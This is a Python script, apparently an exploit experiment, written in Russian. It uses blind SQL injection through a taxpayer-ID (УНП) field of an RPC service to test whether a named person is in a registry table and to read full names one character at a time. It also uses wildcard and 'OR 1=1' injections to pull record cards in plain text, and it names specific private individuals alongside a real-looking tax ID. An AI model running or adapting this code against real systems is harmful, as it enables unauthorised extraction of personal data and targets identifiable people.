"""Эксперимент: два канала чтения ФИО и поиск субъекта по имени.

1) Слепой канал: условие в слоте УНП (`x'OR (<cond>)--`), ответ 107 B = истина,
   153 B = ложь.  Читаем ФИО посимвольно — 163 запроса на запись.

2) Канал карточки: обычный запрос приложения (без инъекции) возвращает в теле
   ответа DTO `Data` с полями (пустое, код состояния, ФИО, УНП) — то есть ФИО
   открытым текстом.  Если ФИО можно задать шаблоном, карточка отдаёт имя
   без единой слепой пробы.

Запуск:
    python3 tools/grp/exp_name.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, session_request  # noqa: E402

DUMMY = 'Тест Тест Тест'
SUBJECT = 'Мистечко Владислав Павлович'
KNOWN_UNP = '100682474'
KNOWN_NAME = 'Лесковская Тамара Афанасьевна'


def raw(fio, unp, timeout=40):
    frame = build_frame(fio, unp)
    st, data, elapsed = session_request(frame, timeout=timeout)
    return st, data, elapsed


def truth(cond, fio=DUMMY, timeout=40):
    """Слепой оракул: True/False по наличию //OK[ в ответе."""
    payload = "x'OR (%s)--" % cond
    st, data, elapsed = raw(fio, payload, timeout)
    ok = b'//OK[' in data
    return ok, len(data), elapsed, data


def card(fio, unp, timeout=40):
    """Обычный запрос приложения: возвращает ли карточку и что в ней."""
    st, data, elapsed = raw(fio, unp, timeout)
    return st, len(data), elapsed, data


def show(title, st, n, elapsed, data, limit=400):
    text = data.decode('utf-8', 'replace')
    print('--- %s' % title)
    print('    статус=%s байт=%d %.2fs' % (st, n, elapsed))
    print('    %s' % text[:limit].replace('\n', ' '))
    print()


def main():
    print('== 1. слепой канал: поиск по имени в области видимости запроса ==')
    for label, cond in (
        ('FULL_NAME = имя (как есть)', "FULL_NAME='%s'" % SUBJECT),
        ('FULL_NAME = имя (ВЕРХНИЙ РЕГИСТР)', "FULL_NAME='%s'" % SUBJECT.upper()),
        ('EXISTS по REESTRFL_RN (как есть)',
         "EXISTS(SELECT 1 FROM REESTRFL_RN WHERE FULL_NAME='%s')" % SUBJECT),
        ('EXISTS по REESTRFL_RN (ВЕРХНИЙ)',
         "EXISTS(SELECT 1 FROM REESTRFL_RN WHERE FULL_NAME='%s')" % SUBJECT.upper()),
        ('контроль: заведомо чужое имя',
         "EXISTS(SELECT 1 FROM REESTRFL_RN WHERE FULL_NAME='%s')" % ('Петров Пётр Пётрович')),
    ):
        ok, n, elapsed, data = truth(cond)
        print('    %-42s %-5s  %d B  %.2fs' % (label, 'ИСТИНА' if ok else 'ложь', n, elapsed))
        print()

    print('== 2. канал карточки: ФИО открытым текстом ==')
    st, n, elapsed, data = card(KNOWN_NAME, KNOWN_UNP)
    show('карточка: верные УНП+ФИО (контроль)', st, n, elapsed, data)

    st, n, elapsed, data = card('%', KNOWN_UNP)
    show('карточка: ФИО="%" + верный УНП', st, n, elapsed, data)

    st, n, elapsed, data = card('_%', KNOWN_UNP)
    show('карточка: ФИО="_%" + верный УНП', st, n, elapsed, data)

    st, n, elapsed, data = card('%афанасьевна%', KNOWN_UNP)
    show('карточка: ФИО="%афанасьевна%" + верный УНП', st, n, elapsed, data)

    st, n, elapsed, data = card('%', "x' OR 1=1 --")
    show('инъекция 1=1 + ФИО="%" (много карточек?)', st, n, elapsed, data, 900)

    st, n, elapsed, data = card('%', "x' OR 1=1 --")
    show('инъекция 1=1 + ФИО="%" (повтор)', st, n, elapsed, data, 900)


if __name__ == '__main__':
    main()
